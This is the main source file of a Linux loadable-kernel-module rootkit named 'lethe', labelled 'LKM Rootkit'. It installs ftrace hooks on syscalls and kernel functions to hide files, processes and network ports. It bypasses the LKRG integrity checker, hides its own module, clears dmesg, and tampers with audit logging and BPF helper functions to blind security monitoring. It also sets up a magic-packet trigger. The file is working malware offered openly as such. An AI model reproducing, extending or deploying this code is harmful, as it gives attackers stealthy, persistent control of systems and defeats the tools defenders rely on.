#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>

#include "ftrace_helper.h"
#include "hook_window.h"
#include "module_hider.h"
#include "dmesg_filter.h"
#include "lkrg_bypass.h"
#include "sys_hooks.h"
#include "net_diag.h"
#include "trace_hooks.h"
#include "bpf_hooks.h"
#include "bpf_shim.h"
#include "magic_packet.h"

MODULE_LICENSE("GPL");
MODULE_AUTHOR("SUNSHINE");
MODULE_DESCRIPTION("LKM Rootkit");
MODULE_VERSION("0.6");

static bool hide = true;
module_param(hide, bool, 0444);

static bool use_window;
module_param(use_window, bool, 0444);

static int active_ms = 200;
module_param(active_ms, int, 0444);

static int sleep_s = 10;
module_param(sleep_s, int, 0444);

static struct hook_slot base_hooks[] = {
	HOOK("__x64_sys_getdents64", hooked_getdents64, &orig_getdents64),
	HOOK("__x64_sys_openat", hooked_openat, &orig_openat),
	HOOK("__x64_sys_newfstatat", hooked_newfstatat, &orig_newfstatat),
	HOOK("__x64_sys_statx", hooked_statx, &orig_statx),
	HOOK("__x64_sys_kill", hooked_kill, &orig_kill),
	HOOK("__x64_sys_tgkill", hooked_tgkill, &orig_tgkill),
	HOOK("__x64_sys_tkill", hooked_tkill, &orig_tkill),
	HOOK("__x64_sys_unlink", hooked_unlink, &orig_unlink),
	HOOK("__x64_sys_unlinkat", hooked_unlinkat, &orig_unlinkat),
	HOOK("__x64_sys_rename", hooked_rename, &orig_rename),
	HOOK("__x64_sys_renameat2", hooked_renameat2, &orig_renameat2),
	HOOK("__x64_sys_read", hooked_read, &orig_read),
	HOOK("__x64_sys_recvmsg", hooked_recvmsg, &orig_recvmsg),
	HOOK("__x64_sys_recvfrom", hooked_recvfrom, &orig_recvfrom),
	HOOK("__x64_sys_clone", hooked_clone, &orig_clone),
	HOOK("__x64_sys_clone3", hooked_clone3, &orig_clone3),
	HOOK("wake_up_new_task", hooked_wake_up_new_task, &orig_wake_up_new_task),
};

static struct hook_slot port_hooks[] = {
	HOOK("netlink_unicast", hooked_netlink_unicast, &orig_netlink_unicast),
	HOOK("inet_sk_diag_fill", hooked_inet_sk_diag_fill, &orig_inet_sk_diag_fill),
	HOOK("udp_sk_diag_fill", hooked_udp_sk_diag_fill, &orig_udp_sk_diag_fill),
	HOOK("tpacket_rcv", hooked_tpacket_rcv, &orig_tpacket_rcv),
	HOOK("packet_rcv", hooked_packet_rcv, &orig_packet_rcv),
};

static struct hook_slot sec_hooks[] = {
	HOOK("audit_log_start", hooked_audit_log_start, &orig_audit_log_start),
	HOOK("bpf_ringbuf_reserve", hooked_bpf_ringbuf_reserve, &orig_bpf_ringbuf_reserve),
	HOOK("bpf_ringbuf_output", hooked_bpf_ringbuf_output, &orig_bpf_ringbuf_output),
	HOOK("bpf_map_lookup_elem", hooked_bpf_map_lookup_elem, &orig_bpf_map_lookup_elem),
	HOOK("bpf_map_update_elem", hooked_bpf_map_update_elem, &orig_bpf_map_update_elem),
	HOOK("bpf_perf_event_output", hooked_bpf_perf_event_output, &orig_bpf_perf_event_output),
	HOOK("bpf_get_current_pid_tgid", hooked_bpf_get_current_pid_tgid, &orig_bpf_get_current_pid_tgid),
	HOOK("bpf_get_current_comm", hooked_bpf_get_current_comm, &orig_bpf_get_current_comm),
	HOOK("account_process_tick", hooked_account_process_tick, &orig_account_process_tick),
	HOOK("__x64_sys_readlinkat", hooked_readlinkat, &orig_readlinkat),
	HOOK("__x64_sys_readlink", hooked_readlink, &orig_readlink),
	HOOK("__x64_sys_chdir", hooked_chdir, &orig_chdir),
};

static int __init lethe_init(void)
{
	int i, err;

	lkrg_bypass_init();

	filters_init();
	if (hide)
		filters_hide_self();
	err = magic_init();
	if (err)
		return err;
	err = tcp_filter_init();
	if (err)
		return err;
	err = net_seq_hooks_init();
	if (err)
		return err;

	err = hook_engine_init(base_hooks, ARRAY_SIZE(base_hooks));
	if (err)
		goto err_seq;
	if (use_window) {
		u64 a = (u64)active_ms * 1000;
		u64 s = (u64)sleep_s * 1000000;
		hook_engine_pause();
		err = window_start(a / 2, a, s / 2, s);
		if (err) {
			hook_engine_exit();
			goto err_seq;
		}
	}
	if (hide_port > 0) {
		for (i = 0; i < (int)ARRAY_SIZE(port_hooks); i++) {
			err = hook_engine_add(&port_hooks[i]);
			if (err) {
				hook_engine_exit();
				goto err_seq;
			}
		}
	}
	for (i = 0; i < (int)ARRAY_SIZE(sec_hooks); i++) {
		err = hook_engine_add(&sec_hooks[i]);
		if (err)
			pr_warn("lethe: optional hook %s unavailable (%d)\n",
				sec_hooks[i].sym, err);
	}

	bpf_shim_kretprobe_init();

	if (hide)
		module_hide(&__this_module);
	dmesg_clear();
	return 0;

err_seq:
	net_seq_hooks_exit();
	magic_exit();
	return err;
}

static void __exit lethe_exit(void)
{
	bpf_shim_kretprobe_exit();

	if (use_window)
		window_stop();

	hook_engine_exit();
	net_seq_hooks_exit();
	magic_exit();
	module_unhide(&__this_module);
}
module_init(lethe_init);
module_exit(lethe_exit);
